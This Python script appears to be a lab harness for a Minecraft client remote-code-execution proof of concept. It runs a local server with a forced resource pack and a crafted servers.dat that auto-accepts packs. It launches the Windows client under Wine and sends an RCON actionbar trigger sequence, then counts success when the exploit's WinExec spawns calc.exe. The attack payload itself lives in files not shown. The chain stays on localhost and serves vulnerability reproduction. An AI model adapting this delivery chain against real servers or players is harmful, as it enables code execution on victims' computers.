#!/usr/bin/env python3
"""Run the minecraft2shell chain on a Linux host, with the Windows client under Wine.

Linux Java runs the vanilla server 26.3, a small HTTP server serves the pack,
the Windows client 26.3 with the stock lwjgl-freetype runs under Wine on an X
display, and the trigger sends the fixed actionbar sequence over RCON, as in
the upstream PoC. Everything stays on 127.0.0.1.

    xvfb-run -a -s "-screen 0 1920x1080x24 +extension GLX +render" \
        python3 lab/wine/run.py --pack resourcepack/www/resource-pack.zip --record demo.mp4

Several labs can share a host: --server-port, --rcon-port and --http-port move the three
listeners, and --root keeps the files of each lab apart.

Requires lab/wine/prepare.py to have run for the same --root.
"""
import argparse
import hashlib
import json
import os
import re
import secrets
import shutil
import signal
import struct
import subprocess
import sys
import threading
import time
import urllib.request
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "tools"))
from trigger import RconClient, RconError, run_sequence  # noqa: E402

PLAYER = "LabClient"
DEFAULT_PORTS = (25565, 25575, 8766)        # game, RCON, pack host
WINDOW = (1280, 720)
UPSTREAM_JVM_FLAGS = ["-Xms2G", "-Xmx4G", "-XX:+UseCompactObjectHeaders", "-XX:+AlwaysPreTouch",
                      "-XX:+UseStringDeduplication", "-XX:+UseZGC", "-XX:StackShadowPages=32"]
LOG = sys.stdout


def stamp():
    return time.strftime("%H:%M:%S")


def say(message):
    print(f"[{stamp()}] {message}", file=LOG, flush=True)


def nbt_string(value):
    encoded = value.encode("utf-8")
    return struct.pack(">H", len(encoded)) + encoded


def write_client_files(client_dir, server_port):
    client_dir.mkdir(parents=True, exist_ok=True)
    (client_dir / "options.txt").write_text(
        'version:5023\nresourcePacks:[]\nincompatibleResourcePacks:[]\nfullscreen:false\npreferredGraphicsBackend:"opengl"\n'
        'tutorialStep:none\nskipMultiplayerWarning:true\n')
    # A server list entry that trusts the lab server for packs, so the client does not ask (as the upstream PoC does).
    data = bytearray(b"\x0a\x00\x00")
    data += b"\x09" + nbt_string("servers") + b"\x0a" + struct.pack(">I", 1)
    data += b"\x01" + nbt_string("hidden") + b"\x01"
    data += b"\x08" + nbt_string("ip") + nbt_string(f"127.0.0.1:{server_port}")
    data += b"\x08" + nbt_string("name") + nbt_string("Minecraft Server")
    data += b"\x01" + nbt_string("acceptTextures") + b"\x01"
    data += b"\x00\x00"
    (client_dir / "servers.dat").write_bytes(data)


def write_server_files(server_dir, rcon_password, pack_sha1, ports):
    server_port, rcon_port, http_port = ports
    server_dir.mkdir(parents=True, exist_ok=True)
    (server_dir / "eula.txt").write_text("eula=true\n")
    lines = ["server-ip=127.0.0.1", f"server-port={server_port}", "online-mode=false", "white-list=false",
             "enforce-whitelist=false", "enable-status=true", "max-players=4", "view-distance=2",
             "simulation-distance=2", "difficulty=peaceful", "spawn-monsters=false", "pause-when-empty-seconds=0",
             "sync-chunk-writes=false", "level-type=minecraft:flat", "level-name=world-lab",
             "enable-rcon=true", f"rcon.port={rcon_port}", f"rcon.password={rcon_password}", "broadcast-rcon-to-ops=false",
             f"resource-pack=http://127.0.0.1:{http_port}/resource-pack.zip", f"resource-pack-sha1={pack_sha1}",
             f"resource-pack-id={uuid.uuid4()}", "require-resource-pack=true"]
    (server_dir / "server.properties").write_text("\n".join(lines) + "\n")


class PackHandler(BaseHTTPRequestHandler):
    pack = Path("resource-pack.zip")
    served = threading.Event()

    def do_GET(self):
        if self.path != "/resource-pack.zip":
            self.send_error(404)
            return
        body = PackHandler.pack.read_bytes()
        self.send_response(200)
        self.send_header("Content-Type", "application/zip")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        PackHandler.served.set()
        say("PACK_SERVED the client downloaded the pack")

    def log_message(self, *_):
        return


def text_contains(path, needle):
    try:
        return needle in Path(path).read_text(encoding="utf-8", errors="replace")
    except FileNotFoundError:
        return False


def wait_for(label, predicate, timeout, processes=()):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate():
            return
        for process in processes:
            if process.poll() is not None:
                raise RuntimeError(f"{label}: a process exited early with code {process.returncode}")
        time.sleep(0.25)
    raise TimeoutError(f"timed out waiting for {label}")


def pack_reloaded(client_dir):
    log = client_dir / "logs/latest.log"
    try:
        return any("Reloading ResourceManager" in line and "server/" in line for line in log.read_text(errors="replace").splitlines())
    except FileNotFoundError:
        return False


def windows(path):
    return "Z:" + str(Path(path).resolve()).replace("/", "\\")


def client_arguments(deps, run_dir, jvm_flags, version, server_port):
    classpath = ";".join(windows(Path(line)) for line in (deps / "classpath.txt").read_text().split(";"))
    logging_path = windows((deps / "logging-path.txt").read_text().strip())
    natives = windows(deps / "natives")
    return [*jvm_flags, f"-XX:HeapDumpPath={windows(run_dir / 'java_heapdump.hprof')}",
            f"-XX:ErrorFile={windows(run_dir / 'hs_err.log')}", "--enable-native-access=ALL-UNNAMED",
            "--add-exports", "java.base/jdk.internal.misc=ALL-UNNAMED", f"-Djava.library.path={natives}",
            f"-Djna.tmpdir={natives}", f"-Dorg.lwjgl.system.SharedLibraryExtractPath={natives}",
            f"-Dio.netty.native.workdir={natives}", "-Dminecraft.launcher.brand=local-proof",
            "-Dminecraft.launcher.version=1", f"-Dlog4j.configurationFile={logging_path}", "-cp", classpath,
            "net.minecraft.client.main.Main", "--username", PLAYER, "--version", version,
            "--gameDir", windows(run_dir / "client"), "--assetsDir", windows(deps / "assets"),
            "--assetIndex", (deps / "asset-index.txt").read_text().strip(),
            "--uuid", "00000000000000000000000000000001", "--accessToken", "0", "--clientId", "0", "--xuid", "0",
            "--versionType", "release", "--width", str(WINDOW[0]), "--height", str(WINDOW[1]),
            "--quickPlayMultiplayer", f"127.0.0.1:{server_port}"]


def calculators():
    """(pid, parent pid, parent name) of every calc.exe process."""
    found = []
    for entry in Path("/proc").iterdir():
        if not entry.name.isdigit():
            continue
        try:
            if (entry / "comm").read_text().strip() != "calc.exe":
                continue
            parent = int((entry / "stat").read_text().rsplit(")", 1)[1].split()[1])
            parent_name = (Path("/proc") / str(parent) / "comm").read_text().strip() if parent else "?"
        except (OSError, IndexError, ValueError):
            continue
        found.append((int(entry.name), parent, parent_name))
    return found


def xdotool(*arguments, env):
    return subprocess.run(["xdotool", *arguments], env=env, capture_output=True, text=True).stdout.strip()


def game_window(env):
    """(x, y, width, height) of the game window, or None. The game also owns a small hidden helper window."""
    candidates = []
    for window in xdotool("search", "--name", "Minecraft", env=env).splitlines():
        # without a window manager xdotool prints the position as "320,180 (screen: 0)"
        geometry = xdotool("getwindowgeometry", window, env=env)
        position = re.search(r"Position:\s*(-?\d+),\s*(-?\d+)", geometry)
        size = re.search(r"Geometry:\s*(\d+)x(\d+)", geometry)
        if position and size:
            candidates.append(tuple(int(value) for value in (*position.groups(), *size.groups())))
    return max(candidates, key=lambda item: item[2] * item[3]) if candidates else None


def pixels(env, rectangle):
    """Raw RGB pixels of a rectangle of the display."""
    x, y, width, height = rectangle
    output = subprocess.run(["ffmpeg", "-hide_banner", "-loglevel", "error", "-f", "x11grab", "-video_size", f"{width}x{height}",
                             "-i", f"{env['DISPLAY']}+{x},{y}", "-frames:v", "1", "-f", "rawvideo", "-pix_fmt", "rgb24", "-"],
                            env=env, capture_output=True)
    return output.stdout if len(output.stdout) == width * height * 3 else b""


def at(data, width, x, y):
    offset = (y * width + x) * 3
    return tuple(data[offset:offset + 3])


def welcome_dialog_shown(env, window):
    """The first-run welcome of the game: a dark box above a grey Continue button (positions for a 1280x720 window)."""
    if not window:
        return False
    x, y, width, height = window
    data = pixels(env, (x, y, width, height))
    if not data:
        return False
    box, button = at(data, width, 95, 395), at(data, width, 480, 660)
    return max(box) < 48 and 80 <= button[0] <= 215 and max(button) - min(button) < 14


def dismiss_welcome(stop, env, note):
    """A fresh game directory stops at a welcome screen before it joins; click Continue until it is gone.

    One click is not enough every time (the game may still be fading the screen in), so the click is
    repeated while the dialog is on screen, and the helper must never die quietly."""
    clicks = 0
    while not stop.is_set():
        try:
            window = game_window(env)
            if welcome_dialog_shown(env, window):
                clicks += 1
                xdotool("mousemove", str(window[0] + 640), str(window[1] + 672), "click", "1", env=env)
                if clicks == 1:
                    note("WELCOME_DISMISSED clicked Continue on the first-run welcome")
                elif clicks % 10 == 0:
                    note(f"WELCOME_STILL_SHOWN after {clicks} clicks on Continue (window {window})")
        except Exception as error:
            note(f"WELCOME_CLICK_FAILED {error!r}")
        time.sleep(1.5)


class Recorder:
    def __init__(self, env, path, size, framerate=15):
        self.process = subprocess.Popen(
            ["ffmpeg", "-hide_banner", "-loglevel", "error", "-y", "-f", "x11grab", "-framerate", str(framerate),
             "-video_size", f"{size[0]}x{size[1]}", "-i", env["DISPLAY"], "-c:v", "libx264", "-preset", "veryfast",
             "-crf", "20", "-pix_fmt", "yuv420p", str(path)], env=env, stdin=subprocess.DEVNULL)

    def stop(self):
        if self.process.poll() is None:
            self.process.send_signal(signal.SIGINT)
            try:
                self.process.wait(60)
            except subprocess.TimeoutExpired:
                self.process.kill()


def stop(process):
    if process is not None and process.poll() is None:
        process.terminate()
        try:
            process.wait(20)
        except subprocess.TimeoutExpired:
            process.kill()


def family(pid):
    """A pid and all of its descendants."""
    parents = {}
    for entry in Path("/proc").iterdir():
        if entry.name.isdigit():
            try:
                parents[int(entry.name)] = int((entry / "stat").read_text().rsplit(")", 1)[1].split()[1])
            except (OSError, IndexError, ValueError):
                continue
    found, frontier = set(), {pid}
    while frontier:
        found |= frontier
        frontier = {child for child, parent in parents.items() if parent in frontier and child not in found}
    return found


def stop_calculators(client_pid, pids):
    """End the calc.exe stand-ins of this run only: the recorded ones and those under its client process."""
    mine = family(client_pid) if client_pid is not None else set()
    for pid, _, _ in calculators():
        if pid in mine or pid in pids:
            try:
                os.kill(pid, signal.SIGKILL)
            except OSError:
                pass


def ensure_calculator(prefix, note):
    """Wine ships no Calculator: the exploit's WinExec("calc.exe") starts this stand-in that reports its parent."""
    target = prefix / "drive_c/windows/system32/calc.exe"
    if target.is_file():
        return
    compiler = shutil.which("x86_64-w64-mingw32-gcc")
    if not compiler:
        note("no calc.exe in the Wine prefix and no x86_64-w64-mingw32-gcc: WinExec would start nothing")
        return
    subprocess.run([compiler, "-municode", "-mwindows", "-O2", "-o", str(target),
                    str(Path(__file__).resolve().parent / "calc.c")], check=True)
    note("calc.exe built into the Wine prefix (stand-in for the Windows Calculator)")


def display_size(env):
    output = subprocess.run(["xdotool", "getdisplaygeometry"], env=env, capture_output=True, text=True).stdout.split()
    return (int(output[0]), int(output[1])) if len(output) == 2 else (1920, 1080)


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--root", type=Path, default=Path.home() / ".cache" / "ncs_minacraft_rce")
    parser.add_argument("--pack", type=Path, required=True)
    parser.add_argument("--record", type=Path, help="write an mp4 of the display")
    parser.add_argument("--shots", action="store_true", help="screenshots at the stages, in the run directory")
    parser.add_argument("--phases", default="F,A")
    parser.add_argument("--quiet", type=float, default=15, help="seconds before each phase (upstream: 15)")
    parser.add_argument("--delay", type=float, help="seconds between actionbars (upstream: 0.65 for F, 1.2 for A)")
    parser.add_argument("--join-timeout", type=float, default=900)
    parser.add_argument("--jvm-flags", default=" ".join(UPSTREAM_JVM_FLAGS))
    parser.add_argument("--keep", action="store_true", help="leave server, client and pack host running")
    parser.add_argument("--server-port", type=int, default=DEFAULT_PORTS[0], help="game server port (default: 25565)")
    parser.add_argument("--rcon-port", type=int, default=DEFAULT_PORTS[1], help="RCON port (default: 25575)")
    parser.add_argument("--http-port", type=int, default=DEFAULT_PORTS[2], help="port of the pack host (default: 8766)")
    parser.add_argument("--wine-debug", default="-all", help="WINEDEBUG value for the client (default: -all)")
    args = parser.parse_args(argv)
    ports = (args.server_port, args.rcon_port, args.http_port)
    for signal_number in (signal.SIGTERM, signal.SIGINT):        # so that the cleanup below runs
        signal.signal(signal_number, lambda *_: sys.exit(1))
    if "DISPLAY" not in os.environ:
        sys.exit("no X display: run the script through xvfb-run (see the usage above)")
    if not shutil.which("wine"):
        sys.exit("wine is not installed")

    root = args.root.expanduser()
    deps, prefix = root / "deps", root / "wine"
    if not (deps / "classpath.txt").is_file():
        sys.exit(f"{deps} is not prepared: run lab/wine/prepare.py --root {root} first")
    env = {**os.environ, "WINEPREFIX": str(prefix), "WINEDEBUG": args.wine_debug, "LIBGL_ALWAYS_SOFTWARE": "1"}
    if not prefix.is_dir():
        # wineboot stops at a dialog when no wine-mono or wine-gecko package is installed; the game needs neither
        boot = {**env, "WINEDLLOVERRIDES": ",".join(filter(None, [env.get("WINEDLLOVERRIDES", ""), "mscoree,mshtml="]))}
        subprocess.run(["wineboot", "--init"], env=boot, check=False)
        subprocess.run(["wineserver", "-w"], env=boot, check=False)
        for package in ("Mono", "Gecko"):    # later wineboot runs of the prefix must not ask either
            subprocess.run(["wine", "reg", "add", f"HKCU\\Software\\Wine\\{package}", "/v", "Disable", "/t", "REG_SZ",
                            "/d", "yes", "/f"], env=env, check=False, stdout=subprocess.DEVNULL)
    ensure_calculator(prefix, say)

    global LOG
    run_dir = root / "runs" / (time.strftime("%Y%m%d-%H%M%S") + "-" + uuid.uuid4().hex[:6])
    server_dir, client_dir = run_dir / "server", run_dir / "client"
    run_dir.mkdir(parents=True)
    log_file = open(run_dir / "run.log", "w", encoding="utf-8")

    class Tee:
        def write(self, text):
            sys.stdout.write(text)
            log_file.write(text)

        def flush(self):
            sys.stdout.flush()
            log_file.flush()

    LOG = Tee()
    write_client_files(client_dir, ports[0])
    rcon_password = secrets.token_hex(16)
    pack_sha1 = hashlib.sha1(args.pack.read_bytes()).hexdigest().upper()
    write_server_files(server_dir, rcon_password, pack_sha1, ports)
    PackHandler.pack = args.pack
    say(f"run directory {run_dir}")
    say(f"PORTS game {ports[0]} rcon {ports[1]} pack host {ports[2]}")
    say(f"PACK_LAYOUT pack {args.pack.name} sha1 {pack_sha1}")

    result = {"success": False, "pack": str(args.pack), "pack_sha1": pack_sha1, "run_dir": str(run_dir),
              "calculator_pids": [], "timeline": []}
    httpd = ThreadingHTTPServer(("127.0.0.1", ports[2]), PackHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    server_out = open(run_dir / "server.log", "w", encoding="utf-8")
    client_out = open(run_dir / "client.log", "w", encoding="utf-8")
    server = client = recorder = panel = None
    baseline = {pid for pid, _, _ in calculators()}
    java = next((deps / "runtime").rglob("java.exe"))
    version = json.loads((deps / "metadata" / "26.3.json").read_text())["id"]

    def watch():
        for pid, parent, parent_name in calculators():
            if pid not in baseline and pid not in result["calculator_pids"]:
                result["calculator_pids"].append(pid)
                result["timeline"].append(f"{stamp()} CALCULATOR_PROCESS pid={pid} parent={parent_name}({parent})")
                say(f"CALCULATOR_PROCESS PID={pid} started by {parent_name} ({parent})")

    def shot(name):
        if args.shots:
            subprocess.run(["ffmpeg", "-hide_banner", "-loglevel", "error", "-y", "-f", "x11grab",
                            "-video_size", f"{display_size(env)[0]}x{display_size(env)[1]}", "-i", env["DISPLAY"],
                            "-frames:v", "1", str(run_dir / name)], env=env, check=False)

    try:
        server = subprocess.Popen(["java", "-Xms256M", "-Xmx1G", "-jar",
                                   str(next((deps / "server").glob("minecraft-*-server.jar"))), "nogui"],
                                  stdout=server_out, stderr=server_out, cwd=server_dir)
        wait_for("server startup", lambda: text_contains(run_dir / "server.log", "Done ("), 300, (server,))
        say("SERVER_READY")
        shot("01-server-ready.png")
        if args.record:
            recorder = Recorder(env, args.record, display_size(env))
        client = subprocess.Popen(["wine", str(java), *client_arguments(deps, run_dir, args.jvm_flags.split(), version, ports[0])],
                                  cwd=client_dir, env=env, stdout=client_out, stderr=client_out, start_new_session=True)
        say(f"CLIENT_STARTED launcher pid={client.pid}")
        stop_welcome = threading.Event()
        threading.Thread(target=dismiss_welcome, args=(stop_welcome, env, say), daemon=True).start()
        wait_for("client join and pack fetch",
                 lambda: PackHandler.served.is_set() and text_contains(run_dir / "server.log", f"{PLAYER} joined the game"),
                 args.join_timeout, (server, client))
        stop_welcome.set()
        say("CLIENT_JOINED")
        wait_for("client resource-pack reload", lambda: pack_reloaded(client_dir), 300, (server, client))
        say("STOCK_CLIENT_PACK_READY")
        result["timeline"].append(f"{stamp()} PACK_READY")
        shot("02-pack-ready.png")
        time.sleep(args.quiet)
        phases = tuple(phase.strip().upper() for phase in args.phases.split(",") if phase.strip())
        stop_watch = threading.Event()
        watcher = threading.Thread(target=lambda: [watch() or time.sleep(0.25) for _ in iter(stop_watch.is_set, False)], daemon=True)
        watcher.start()
        try:
            with RconClient("127.0.0.1", ports[1], rcon_password) as console:
                result["sent"] = run_sequence(console, player=PLAYER, phases=phases, quiet=args.quiet, delay=args.delay, log=say)
        except (ConnectionError, OSError, RconError) as error:
            result["trigger_error"] = str(error)
            say(f"TRIGGER_INTERRUPTED {error}")
        finally:
            stop_watch.set()
            watcher.join()
        for _ in range(20):
            watch()
            if result["calculator_pids"]:
                break
            time.sleep(0.25)
        result["success"] = bool(result["calculator_pids"])
        shot("03-after-trigger.png")
        say(f"POC_SUCCESS Calculator PID(s): {', '.join(map(str, result['calculator_pids']))}" if result["success"]
            else "POC_FAILURE no Calculator process appeared")
    except Exception as error:
        result["error"] = str(error)
        say(f"POC_FAILURE {error}")
        shot("00-failure.png")
    finally:
        time.sleep(5)
        if client is not None and client.poll() is not None:
            result["client_exit_code"] = client.returncode
        shot("04-end.png")
        if recorder is not None:
            recorder.stop()
        if not args.keep:
            stop(client)
            stop(server)
            stop_calculators(client.pid if client is not None else None, set(result["calculator_pids"]))
        httpd.shutdown()
        for handle in (server_out, client_out):
            handle.close()
        (run_dir / "result.json").write_text(json.dumps(result, indent=2) + "\n")
        say(f"RESULT_FILE {run_dir / 'result.json'}")
        log_file.close()
    return 0 if result["success"] else 1


if __name__ == "__main__":
    sys.exit(main())
